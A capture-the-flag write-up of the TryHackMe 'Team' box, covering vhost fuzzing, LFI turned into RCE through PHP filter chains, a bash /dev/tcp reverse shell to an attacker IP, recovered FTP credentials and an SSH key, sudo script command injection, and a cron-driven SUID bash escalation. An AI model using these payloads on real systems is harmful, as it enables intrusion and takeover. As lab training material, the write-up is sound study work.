# Team — TryHackMe

> **Platform:** TryHackMe · **Difficulty:** Easy
> **Attack chain:** vhost enumeration → LFI → PHP filter chain RCE → reverse shell → FTP creds → SSH key in `sshd_config` → sudo script command injection → group-writable cron script → SUID bash → root

---

## 1. Recon

![[Screenshot_20261112_171421.png]]

**Initial fingerprint:**

| Property | Value |
|---|---|
| OS | Ubuntu |
| Web server | Apache HTTP Server |

### 1.1 Nmap

**Full port scan:**

```sh
sudo nmap -p- --min-rate 10000 -oA allports team.thm
[sudo] password for oxdeadbeef:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-12 17:17 -0300
Nmap scan report for team.thm (10.65.177.101)
Host is up (0.22s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

**Service / version scan:**

```sh
sudo nmap -p 21,22,80 -sC -sV -oA deep team.thm
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-12 17:19 -0300
Nmap scan report for team.thm (10.65.177.101)
Host is up (0.22s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 de:76:59:cf:f1:82:6f:c8:a4:74:21:eb:2e:00:03:a3 (RSA)
|   256 0d:1d:f2:65:b6:6a:ec:9b:c3:5c:ef:0f:80:a4:f2:5d (ECDSA)
|_  256 de:d1:bf:d9:ae:79:a5:88:19:a8:36:af:80:f3:94:99 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Team
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.68 seconds
```

**Takeaway:** three services exposed — FTP (21), SSH (22) and HTTP (80).

### 1.2 FFUF

#### Directory enumeration

```sh
ffuf -u 'http://team.thm/FUZZ' -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt

       /'___\  /'___\           /'___\
      /\ \__/ /\ \__/  __  __  /\ \__/
      \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
       \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
        \ \_\   \ \_\  \ \____/  \ \_\
         \/_/    \/_/   \/___/    \/_/

      v2.3.0
________________________________________________

:: Method           : GET
:: URL              : http://team.thm/FUZZ
:: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

#                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 144ms]
# Priority ordered case-sensitive list, where entries were found [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 144ms]
# on at least 2 different hosts [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 1183ms]
#                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 2186ms]
                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 3236ms]
scripts                 [Status: 301, Size: 306, Words: 20, Lines: 10, Duration: 205ms]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 3221ms]
# Attribution-Share Alike 3.0 License. To view a copy of this [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 3221ms]
assets                  [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 205ms]
# directory-list-2.3-medium.txt [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4143ms]
# Suite 300, San Francisco, California, 94105, USA. [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4143ms]
#                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4144ms]
#                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4147ms]
# or send a letter to Creative Commons, 171 Second Street, [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4147ms]
# This work is licensed under the Creative Commons [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4164ms]
images                  [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 4165ms]
# Copyright 2007 James Fisher [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4165ms]
                       [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 150ms]
server-status           [Status: 403, Size: 273, Words: 20, Lines: 10, Duration: 141ms]
:: Progress: [220559/220559] :: Job [1/1] :: 282 req/sec :: Duration: [0:15:07] :: Errors: 0 ::
```

Nothing interesting.

#### Hunting for `.php` files

```sh
ffuf -u 'http://team.thm/FUZZ' -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -e .php

       /'___\  /'___\           /'___\
      /\ \__/ /\ \__/  __  __  /\ \__/
      \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
       \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
        \ \_\   \ \_\  \ \____/  \ \_\
         \/_/    \/_/   \/___/    \/_/

      v2.3.0
________________________________________________

:: Method           : GET
:: URL              : http://team.thm/FUZZ
:: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
:: Extensions       : .php
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

scripts                 [Status: 301, Size: 306, Words: 20, Lines: 10, Duration: 143ms]
assets                  [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 139ms]
images                  [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 195ms]
server-status           [Status: 403, Size: 273, Words: 20, Lines: 10, Duration: 134ms]
:: Progress: [441118/441118] :: Job [1/1] :: 291 req/sec :: Duration: [0:28:58] :: Errors: 0 ::
```

Same story — nothing special.

#### Virtual host fuzzing

```sh
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
    -u http://team.thm \
    -H "Host: FUZZ.team.thm" -fs 11366 -mc all

       /'___\  /'___\           /'___\
      /\ \__/ /\ \__/  __  __  /\ \__/
      \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
       \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
        \ \_\   \ \_\  \ \____/  \ \_\
         \/_/    \/_/   \/___/    \/_/

      v2.3.0
________________________________________________

:: Method           : GET
:: URL              : http://team.thm
:: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
:: Header           : Host: FUZZ.team.thm
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: all
:: Filter           : Response size: 11366
________________________________________________

dev                     [Status: 200, Size: 187, Words: 20, Lines: 10, Duration: 151ms]
www.dev                 [Status: 200, Size: 187, Words: 20, Lines: 10, Duration: 201ms]
www                     [Status: 200, Size: 2966, Words: 140, Lines: 90, Duration: 4544ms]
:: Progress: [4989/4989] :: Job [1/1] :: 232 req/sec :: Duration: [0:00:25] :: Errors: 0 ::
```

Two new vhosts surface: `http://dev.team.thm` and `http://www.dev.team.thm`.

Both lead to the same page:

![[Screenshot_20261112_182853.png]]

Looking at the page source, a comment hints at a likely LFI entry point:

```html
<html>
<head>
 <title>UNDER DEVELOPMENT</title>
</head>
<body>
 Site is being built<a href=script.php?page=teamshare.php </a>  <!-- path to LFI -->
<p>Place holder link to team share</p>
</body>
</html>
```

---

## 2. Foothold — LFI → RCE

### 2.1 Confirming the LFI

The `page=` parameter screams Local File Inclusion. Fuzzing it with Jhaddix's LFI list:

```sh
ffuf -u 'http://dev.team.thm/script.php?page=FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -fs 1
```

**Confirmed — LFI works.** A wide range of local files are readable:

```sh
/etc/apache2/apache2.conf [Status: 200, Size: 7313, Words: 944, Lines: 231, Duration: 139ms]  
/etc/apt/sources.list   [Status: 200, Size: 3331, Words: 338, Lines: 59, Duration: 140ms]  
/etc/crontab            [Status: 200, Size: 721, Words: 103, Lines: 16, Duration: 137ms]  
/etc/fstab              [Status: 200, Size: 424, Words: 62, Lines: 11, Duration: 147ms]  
/etc/group              [Status: 200, Size: 1091, Words: 1, Lines: 72, Duration: 131ms]  
/etc/hosts              [Status: 200, Size: 185, Words: 19, Lines: 9, Duration: 139ms]  
../../../../../../../../../../../../etc/hosts [Status: 200, Size: 185, Words: 19, Lines: 9, Duration: 145ms]  
/etc/hosts.allow        [Status: 200, Size: 412, Words: 82, Lines: 12, Duration: 140ms]  
/etc/hosts.deny         [Status: 200, Size: 712, Words: 128, Lines: 19, Duration: 140ms]  
/etc/init.d/apache2     [Status: 200, Size: 8182, Words: 1500, Lines: 357, Duration: 144ms]  
/etc/issue              [Status: 200, Size: 27, Words: 5, Lines: 4, Duration: 144ms]  
/etc/nsswitch.conf      [Status: 200, Size: 514, Words: 131, Lines: 22, Duration: 133ms]  
/./././././././././././etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 135ms]  
/../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 149ms]  
/etc/passwd             [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 137ms]  
../../../../../../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 137ms]  
../../../../../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 133ms]  
../../../../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 134ms]  
../../../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 135ms]  
../../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 132ms]  
../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 138ms]  
../../../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 138ms]  
../../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 134ms]  
../../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 135ms]  
../../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 133ms]  
../../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 133ms]  
../../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 138ms]  
../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 135ms]  
../../../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 137ms]  
../../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 132ms]  
../../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 134ms]  
../../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 135ms]  
../../../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 134ms]  
../../../../etc/passwd  [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 133ms]  
../../../etc/passwd     [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 132ms]  
../../../../../../etc/passwd&=%3C%3C%3C%3C [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 149ms]  
..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 3468ms]  
/etc/resolv.conf        [Status: 200, Size: 738, Words: 99, Lines: 21, Duration: 181ms]  
/etc/rpc                [Status: 200, Size: 888, Words: 36, Lines: 42, Duration: 183ms]  
/etc/ssh/sshd_config    [Status: 200, Size: 6013, Words: 305, Lines: 170, Duration: 141ms]  
/etc/vsftpd.conf        [Status: 200, Size: 5937, Words: 806, Lines: 161, Duration: 144ms]  
/etc/updatedb.conf      [Status: 200, Size: 557, Words: 60, Lines: 6, Duration: 144ms]  
/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 4461ms]  
..%2F..%2F..%2F%2F..%2F..%2Fetc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 4470ms]  
/proc/net/arp           [Status: 200, Size: 388, Words: 184, Lines: 7, Duration: 151ms]  
/proc/interrupts        [Status: 200, Size: 1854, Words: 831, Lines: 36, Duration: 151ms]  
/proc/loadavg           [Status: 200, Size: 28, Words: 5, Lines: 3, Duration: 151ms]  
/proc/meminfo           [Status: 200, Size: 1420, Words: 487, Lines: 53, Duration: 151ms]  
/proc/cpuinfo           [Status: 200, Size: 2351, Words: 293, Lines: 56, Duration: 151ms]  
/proc/net/tcp           [Status: 200, Size: 1051, Words: 371, Lines: 9, Duration: 151ms]  
/proc/mounts            [Status: 200, Size: 3319, Words: 216, Lines: 45, Duration: 151ms]  
/proc/net/dev           [Status: 200, Size: 450, Words: 237, Lines: 6, Duration: 158ms]  
/proc/self/cmdline      [Status: 200, Size: 28, Words: 1, Lines: 2, Duration: 155ms]  
/proc/self/status       [Status: 200, Size: 1377, Words: 93, Lines: 59, Duration: 150ms]  
/proc/net/route         [Status: 200, Size: 513, Words: 288, Lines: 6, Duration: 158ms]  
/proc/partitions        [Status: 200, Size: 345, Words: 165, Lines: 14, Duration: 155ms]  
/proc/version           [Status: 200, Size: 195, Words: 23, Lines: 3, Duration: 142ms]  
/var/log/dmesg          [Status: 200, Size: 45582, Words: 7014, Lines: 594, Duration: 154ms]  
/var/log/lastlog        [Status: 200, Size: 293461, Words: 2, Lines: 6, Duration: 165ms]  
/var/log/wtmp           [Status: 200, Size: 84481, Words: 2, Lines: 18, Duration: 154ms]  
/var/run/utmp           [Status: 200, Size: 1537, Words: 1, Lines: 2, Duration: 142ms]  
///////../../../etc/passwd [Status: 200, Size: 2203, Words: 18, Lines: 43, Duration: 138ms]
```

### 2.2 LFI → RCE via PHP filter chains

Since the include goes through PHP, I test for the **PHP filter chain** technique to turn file read into code execution. Grabbing the generator from this repo: <https://github.com/synacktiv/php_filter_chain_generator>

```sh
python php_filter_chain_generator.py --chain '<?php phpinfo() ?>'
```

![[2026-12-12_18-26.png]]

![[Screenshot_20261112_191036.png]]

It works — `phpinfo()` executes. Now let's turn it into a webshell.

The webshell works too:

```sh
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]);?>'
```

![[Screenshot_20261112_191413.png]]

### 2.3 Reverse shell

![[Screenshot_20261112_191828.png]]

I wrap the base reverse shell in `bash -c`:

```sh
bash -c 'bash -i >& /dev/tcp/192.168.131.94/4444 0>&1'
```

> **Why the `bash -c` wrapper:** PHP `system()` runs the command through `/bin/sh` — on Ubuntu that's **dash**, which doesn't understand the `>& /dev/tcp/IP/PORT` redirect (it's a bashism). `bash -c` forces the connection to be opened by bash specifically; the inner `bash -i` gives an interactive session over the socket, and `0>&1` duplicates stdin onto the socket so the shell accepts input.

URL-encode the payload with CyberChef (<https://gchq.github.io/CyberChef/>) — don't forget to tick **Encode all special chars**.

![[Screenshot_20261112_191844.png]]

Fire it:

![[Screenshot_20261112_191900.png]]

And we catch the reverse shell:

![[Screenshot_20261112_191947.png]]

---

## 3. User — FTP creds & user.txt

Inspecting the files inside `/var/www`:

![[Screenshot_20261112_200511.png]]

A hint in `robots.txt`:

```
robots.txt: dale
```

![[Screenshot_20261112_200931.png]]

FTP credentials recovered:

```
ftpuser:T3@m$h@r3
```

![[Screenshot_20261112_201041.png]]

![[Screenshot_20261112_201257.png]]

Downloaded `New_site.txt` to my host via FTP:

```ftp
get New_site.txt
```

```
Dale
       I have started coding a new website in PHP for the team to use, this is currently under development. It can be
found at ".dev" within our domain.

Also as per the team policy please make a copy of your "id_rsa" and place this in the relevent config file.

Gyles
```

> Note the strong hint: someone is expected to stash their `id_rsa` inside "the relevant config file" — bookmark that for later.

Grab the `user.txt` flag and go hunting for that key.

![[Screenshot_20261112_202135.png]]

---

## 4. Privilege Escalation

### 4.1 Enumeration with linpeas

```sh
linpeas -h

/usr/share/peass/linpeas
├── linpeas_darwin_amd64
├── linpeas_darwin_arm64
├── linpeas_fat.sh
├── linpeas_linux_386
├── linpeas_linux_amd64
├── linpeas_linux_arm
├── linpeas_linux_arm64
├── linpeas.sh
└── linpeas_small.sh
```

Serve it from the attacker box and pull it onto the target:

```sh
# On the attacker host
cd /usr/share/peass/linpeas
python3 -m http.server 8000

# On the target
wget http://192.168.131.94:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh

# Your host IP will differ — check the current one with `ip addr`
```

Among the findings: **CVE-2021-4034** (PwnKit).

![[Screenshot_20261113_182132.png]]

### 4.2 The SSH key hidden in sshd_config

The note from Gyles mentioned a private key placed in a config file. The obvious candidate:

```
/etc/ssh/sshd_config
```

![[Screenshot_20261113_182408.png]]

That's it — this is what the note meant. Dale stored his private key inside `sshd_config`.

![[Screenshot_20261113_183025.png]]

Copy the key into a local `id_rsa` file.

> **Note:** I restarted the box a few times, which rotated the host SSH key. I didn't clear the stale `known_hosts` entry in time, so connecting by domain failed — I connected over the direct IP instead.

![[Screenshot_20261113_183531.png]]

Logged in successfully as **dale**:

![[Screenshot_20261113_183604.png]]

### 4.3 dale → gyles (sudo command injection)

The `admin_checks` script can be run as **gyles without a password** (allowed in sudoers). Inspecting the script:

```sh
dale@ip-10-65-167-212:/home/gyles$ cat admin_checks
#!/bin/bash

printf "Reading stats.\n"
sleep 1
printf "Reading stats..\n"
sleep 1
read -p "Enter name of person backing up the data: " name
echo $name  >> /var/stats/stats.txt
read -p "Enter 'date' to timestamp the file: " error  # no escaping: input is executed as a command → we enter bash
printf "The Date is "
$error 2>/dev/null

date_save=$(date "+%F-%H-%M")
cp /var/stats/stats.txt /var/stats/stats-$date_save.bak

printf "Stats have been backed up\n"
```

The user-supplied `$error` is run directly as a command — classic injection. Pivot to gyles:

```sh
sudo -u gyles /home/gyles/admin_checks
```

![[Screenshot_20261113_185736.png]]

At the prompt `Enter 'date' to timestamp the file:` we type `bash` — `$error` executes unchecked and we get a shell as gyles. The catch: the prompt is invisible, because bash writes `PS1` to **stderr**, which the script redirects to `/dev/null`.

To get a proper, visible prompt, upgrade the shell:

```sh
script -qc /bin/bash /dev/null
```

This creates a fresh pseudo-terminal (PTY) and runs bash inside it with clean file descriptors. The new shell doesn't inherit the script's `2>/dev/null`, so the prompt is visible again.

### 4.4 gyles → root (group-writable cron script → SUID bash)

Checking gyles's `.bash_history`:

![[Screenshot_20261113_191514.png]]

Unfortunately SUID/SGID had been stripped — so close...

![[Screenshot_20261113_192007.png]]

The history points at a couple of interesting scripts: `/usr/local/bin/main_backup.sh` and `/opt/admin_stuff/script.sh`.

![[Screenshot_20261113_193412.png]]

The backup is owned by root, but it's also runnable by members of the **admin** group — and **gyles is in that group**.

Contents of `/opt/admin_stuff/script.sh`:

```sh
#!/bin/bash
#I have set a cronjob to run this script every minute


dev_site="/usr/local/sbin/dev_backup.sh"
main_site="/usr/local/bin/main_backup.sh"
#Back ups the sites locally
$main_site
$dev_site
```

Because I'm in the admin group, I can edit `main_backup.sh`.

![[Screenshot_20261113_203233.png]]

gyles has no crontab of their own:

I suspect the cron runs as root, but I can't view it directly. Either way, let's edit `main_backup.sh` and see what happens.

```sh
vim /usr/local/bin/main_backup.sh
```

```sh
#!/bin/bash
/bin/chmod u+s /bin/bash
```

This sets the SUID bit on bash. Since the script runs as root via cron, we can escalate. The paths are hardcoded (`/bin/chmod`, `/bin/bash`) because cron runs with an almost empty environment and a minimal `PATH` — relative binary names might not be found. Full paths guarantee execution regardless of environment.

![[Screenshot_20261113_203531.png]]

Reference: <https://gtfobins.github.io/gtfobins/bash/#suid>

```sh
bash -p
```

From GTFOBins:

> This function is performed by the privileged user if the executable has the SUID bit set and the right ownership because the _effective_ privileges are not dropped.

In other words: if a binary has the SUID bit and is owned by root, launching it with `-p` makes bash **not** drop privileges.

![[Screenshot_20261113_203801.png]]

**We are root.**

![[Screenshot_20261113_203855.png]]

---

## Summary

| Stage | Technique |
|---|---|
| Recon | Full nmap, directory + `.php` fuzzing, vhost discovery (`dev.team.thm`) |
| Foothold | LFI in `script.php?page=` → PHP filter chain → RCE → reverse shell |
| User | FTP creds in web root → `New_site.txt` hint → private key in `sshd_config` → SSH as `dale` |
| dale → gyles | Command injection in `sudo`-able `admin_checks` script |
| gyles → root | admin-group-writable cron script sets SUID on bash → `bash -p` |

**Key lessons**

- Always fuzz virtual hosts — the whole chain started with `dev.team.thm`.
- A `page=` style parameter over PHP is a prime candidate for filter-chain RCE, not just file disclosure.
- "Config file" hints in loot are literal — the private key really was pasted into `sshd_config`.
- Unquoted/unescaped user input in privileged scripts, and group-writable files invoked by root cron, are reliable local privesc primitives.

---

## CVSS 3.1 Scoring

Severity of the individual weaknesses in the chain, scored as if this were a real engagement. Vectors can be verified with the [FIRST CVSS 3.1 calculator](https://www.first.org/cvss/calculator/3.1).

| # | Vulnerability | Vector | Base | Severity |
|---|---|---|---|---|
| 1 | LFI in `script.php?page=` → PHP filter chain RCE | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | **9.8** | Critical |
| 2 | Sensitive credentials exposed in web root (`ftpuser` creds, `New_site.txt`) | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | **7.5** | High |
| 3 | Private SSH key stored in world-readable `sshd_config` | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | **7.5** | High |
| 4 | Command injection in `sudo`-able `admin_checks` (dale → gyles) | `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` | **7.8** | High |
| 5 | Group-writable root cron script → SUID bash (gyles → root) | `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` | **7.8** | High |

**Notes on the scoring choices:**

- **#1** is the crown jewel: fully pre-auth (`PR:N`), network-reachable (`AV:N`), and the filter-chain turns file read into arbitrary code execution → full CIA impact = 9.8. If scored as *read-only* LFI (no RCE) it would be `C:H/I:N/A:N` = 7.5.
- **#2 / #3** are information-disclosure primitives (`C:H` only). On their own they don't modify or disrupt the system, hence `I:N/A:N`. Their real danger is as the pivot that enables SSH access — severity in context is higher than the base number suggests.
- **#4 / #5** are local privilege escalations: `AV:L` and `PR:L` because they require an existing low-priv shell. Both yield root, so full CIA impact.
